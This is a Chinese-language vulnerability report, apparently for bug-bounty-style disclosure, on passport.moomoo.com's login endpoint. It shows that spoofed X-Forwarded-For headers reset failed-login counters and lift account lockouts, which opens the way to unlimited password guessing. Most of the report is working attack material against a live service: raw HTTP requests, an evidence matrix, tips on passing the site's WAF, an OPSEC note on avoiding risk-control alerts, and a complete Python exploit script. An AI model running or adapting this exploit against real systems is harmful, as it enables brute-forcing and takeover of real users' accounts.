# Moomoo passport 登录失败计数绕过（X-Forwarded-For 伪造 → 无限口令爆破 / 解除锁定）

- 目标：`https://passport.moomoo.com`
- 入口：`POST /auth/login`（配合 `POST /login/salt` 取盐），页面为 Yii2 + CSRF
- 验证时间/环境：2026-11-05，直连 :443（verify=False），出口 64.176.232.213，请求间隔 3s
- 归类：auth-bypass（限速/锁定绕过），severity medium

## 结论

失败计数的键是 **(账号, 客户端IP)**，而客户端 IP 直接取自 `X-Forwarded-For` / `X-Real-IP`
且不校验来源是否为可信代理。因此：

1. 同一账号轮换 XFF 可把 "N chances remained" 重置回 9 → **无限次口令尝试**；
2. 单桶 10 次触发 `code=9` 锁定，但锁定只作用于那个伪造 IP 桶 → **换一个 XFF 立即恢复 9 次机会**，账号级锁定形同虚设；
3. `/login/salt` 返回确定性 salt，tgtgt 由 (口令, salt) 派生，拿到 salt 后可**离线预计算字典**。

## 前置条件

1. 能直连 `passport.moomoo.com:443`，或所经 CDN **会透传**客户端自带的 `X-Forwarded-For` / `X-Real-IP`。
   若前置层覆盖/剥离该头，本条不成立。
2. 任意合法格式的 `account`（E.164 手机号如 `+16505550888`，或 uid 形式），不需要知道真实口令。
3. 同一 `requests.Session` 内先取 CSRF token（`_csrf-frontend`）和会话 Cookie。
4. `device_id` 用任意 UUID，同一会话内保持不变即可。

## 复现步骤（原始 HTTP）

### 1) 取 CSRF 与前端参数

```http
GET /?lang=2 HTTP/1.1
Host: passport.moomoo.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
```

期望 200，页面含 `<meta name="csrf-token" content="...">` 与 `window._params`
（`domain=moomoo.com`、`domain_name=www.moomoo.com`、`broker_id_sig` 为空）。

### 2) 取盐（无账号存在性 oracle，任意格式账号都返回）

```http
POST /login/salt HTTP/1.1
Host: passport.moomoo.com
Content-Type: application/x-www-form-urlencoded

account=%2B16505550888&device_id=b7f3c1e2-4a5d-4c6e-9f10-111111111111&_csrf-frontend=<token>
```

期望：

```json
{"code":0, "...": "...", "salt": "d2ZuU%h~97ljkpP_", "salt32": "Hql8nA#uXamwORk2omFs5vmGIZs)u7#Z", "require_verify_code": "false"}
```

salt 随会话/设备变化；同一 salt + 已知口令可算出确定 tgtgt，因此可离线预计算字典。

### 3) 一次登录尝试（伪造 XFF）

```http
POST /auth/login HTTP/1.1
Host: passport.moomoo.com
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 203.0.113.10
X-Real-IP: 203.0.113.10

username=%2B16505550888&tgtgt=ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff&device_id=b7f3c1e2-4a5d-4c6e-9f10-111111111111&device_type=web&domain=moomoo.com&domain_name=www.moomoo.com&broker_id_sig=&_csrf-frontend=<token>
```

期望：

```json
{"code":2,"message":"The account and password you've entered don't match. 9 chances remained."}
```

要点：`tgtgt` **任意非空值都会被当作一次真实口令校验**（服务端不校验格式），所以这就是免费的一次口令尝试。

## 判据矩阵（控制变量：只改 XFF）

| # | 动作 | XFF | 期望回显 |
|---|------|-----|----------|
| 1 | 首次失败 | 203.0.113.10 | `code=2` … 9 chances remained |
| 2 | 同桶再失败 | 203.0.113.10 | 8 chances |
| 3 | 同桶再失败 | 203.0.113.10 | 7 chances |
| 4 | 换桶 | 198.51.100.20 | **回到 9 chances**（新桶） |
| 5 | 切回旧桶 | 203.0.113.10 | **6 chances**（旧桶计数保留） |
| 6 | 第三个桶 | 192.0.2.30 | 9 chances |
| 7 | 固定一桶连发 10 次 | 192.0.2.99 | 第 10 次 `{"code":9,"message":"The account login error has reached its limit. Please try again after 06:15 today..."}` |
| 8 | 已锁账号 + 新桶 | 192.0.2.100 / .101 | `code=2` … 9 chances remained（**解锁**） |

第 5 条是分桶（而不是全局限速）的决定性证据；第 8 条是"账号锁定可绕过"的决定性证据。

## 失败时的常见原因

- **计数仍单调递减**：XFF 未被采信（前置 CDN/网关覆盖或只取 remote_addr）→ 此路不通，别继续投。
- **400 / CSRF 报错**：`_csrf-frontend` 与当前 Session 不匹配，整轮重新 GET 首页取新 token。
- **403 / 人机挑战页**：命中了边缘 WAF（该站有路径级 JS WAF，任意 wafToken cookie 可过，另有条目记录）；补浏览器 UA，必要时带 wafToken。
- **返回 code 不是 2/9**：登录体字段不全，检查 `domain` / `domain_name` / `broker_id_sig`（空串也要带）/ `device_type`。
- **连接被重置/超时**：请求过快，间隔加到 3s 以上。
- **别用 /login/salt 枚举账号**：任意格式账号都返回 salt，没有存在性 oracle。
- **OPSEC**：单桶 10 次会锁（虽可绕），高频尝试仍有风控告警风险。

## 脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
passport.moomoo.com 登录失败计数绕过验证（X-Forwarded-For 分桶）
用法:
  python poc.py --account +16505550888                 # 对照矩阵（约 6 请求）
  python poc.py --account +16505550888 --lock-test     # 追加单桶 10 次锁定 + 换桶解锁验证
警告: --lock-test 会把该账号在该伪造 IP 桶内锁掉；只在授权目标上使用。
"""
import argparse, json, re, sys, time, uuid
import requests

BASE = "https://passport.moomoo.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

try:
    requests.packages.urllib3.disable_warnings()
except Exception:
    pass


def new_session():
    s = requests.Session()
    s.verify = False  # 直连源站；有正确 CA 时应打开校验
    s.headers.update({"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9"})
    r = s.get(BASE + "/?lang=2", timeout=20)
    r.raise_for_status()
    m = (re.search(r'name=["\']csrf-token["\'][^>]*content=["\']([^"\']+)', r.text, re.I)
         or re.search(r'content=["\']([^"\']+)["\'][^>]*name=["\']csrf-token["\']', r.text, re.I))
    if not m:
        sys.exit("[-] 未取到 csrf-token（页面结构可能变化）")
    return s, m.group(1)


def get_salt(s, account, device_id, csrf):
    r = s.post(BASE + "/login/salt", timeout=20, data={
        "account": account, "device_id": device_id, "_csrf-frontend": csrf})
    return r.status_code, r.text


def login(s, account, device_id, csrf, xff, tgtgt="f" * 64):
    headers = {
        "X-Forwarded-For": xff,
        "X-Real-IP": xff,
        "Content-Type": "application/x-www-form-urlencoded",
    }
    body = {
        "username": account,
        "tgtgt": tgtgt,
        "device_id": device_id,
        "device_type": "web",
        "domain": "moomoo.com",
        "domain_name": "www.moomoo.com",
        "broker_id_sig": "",
        "_csrf-frontend": csrf,
    }
    r = s.post(BASE + "/auth/login", headers=headers, data=body, timeout=20)
    return r.status_code, r.text


def summarize(text):
    try:
        j = json.loads(text)
        code, msg = j.get("code"), j.get("message", "")
    except Exception:
        return "?", text[:120].replace("\n", " ")
    m = re.search(r"(\d+)\s+chances? remained", msg)
    return code, (m.group(1) if m else msg[:120])


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--account", required=True, help="合法格式账号，如 +16505550888")
    ap.add_argument("--device-id", default=str(uuid.uuid4()))
    ap.add_argument("--ip-a", default="203.0.113.10")
    ap.add_argument("--ip-b", default="198.51.100.20")
    ap.add_argument("--sleep", type=float, default=3.0)
    ap.add_argument("--lock-test", action="store_true")
    a = ap.parse_args()

    s, csrf = new_session()
    print(f"[*] csrf={csrf[:12]}... device_id={a.device_id}")
    st, txt = get_salt(s, a.account, a.device_id, csrf)
    print(f"[*] /login/salt -> {st} {txt[:200]}")

    print("\n[1] 同一 XFF 三次（期望 9 -> 8 -> 7）")
    for _ in range(3):
        st, txt = login(s, a.account, a.device_id, csrf, a.ip_a)
        print(f"    XFF={a.ip_a:<15} -> {st} {summarize(txt)}")
        time.sleep(a.sleep)

    print(f"\n[2] 换 XFF {a.ip_b}（期望回到 9）")
    st, txt = login(s, a.account, a.device_id, csrf, a.ip_b)
    print(f"    XFF={a.ip_b:<15} -> {st} {summarize(txt)}")
    time.sleep(a.sleep)

    print(f"\n[3] 切回 XFF {a.ip_a}（期望 6，证明旧桶保留）")
    st, txt = login(s, a.account, a.device_id, csrf, a.ip_a)
    print(f"    XFF={a.ip_a:<15} -> {st} {summarize(txt)}")

    if a.lock_test:
        ip_lock = "192.0.2.99"
        print(f"\n[4] 固定 XFF {ip_lock} 连发 10 次，第 10 次应 code=9")
        for i in range(10):
            st, txt = login(s, a.account, a.device_id, csrf, ip_lock)
            print(f"    #{i + 1:<2} XFF={ip_lock} -> {st} {summarize(txt)}")
            time.sleep(a.sleep)
        print("\n[5] 已锁桶 vs 新桶（新桶应 code=2 且 9 chances）")
        for ip in ("192.0.2.100", "192.0.2.101"):
            st, txt = login(s, a.account, a.device_id, csrf, ip)
            print(f"    XFF={ip:<15} -> {st} {summarize(txt)}")
            time.sleep(a.sleep)


if __name__ == "__main__":
    main()
```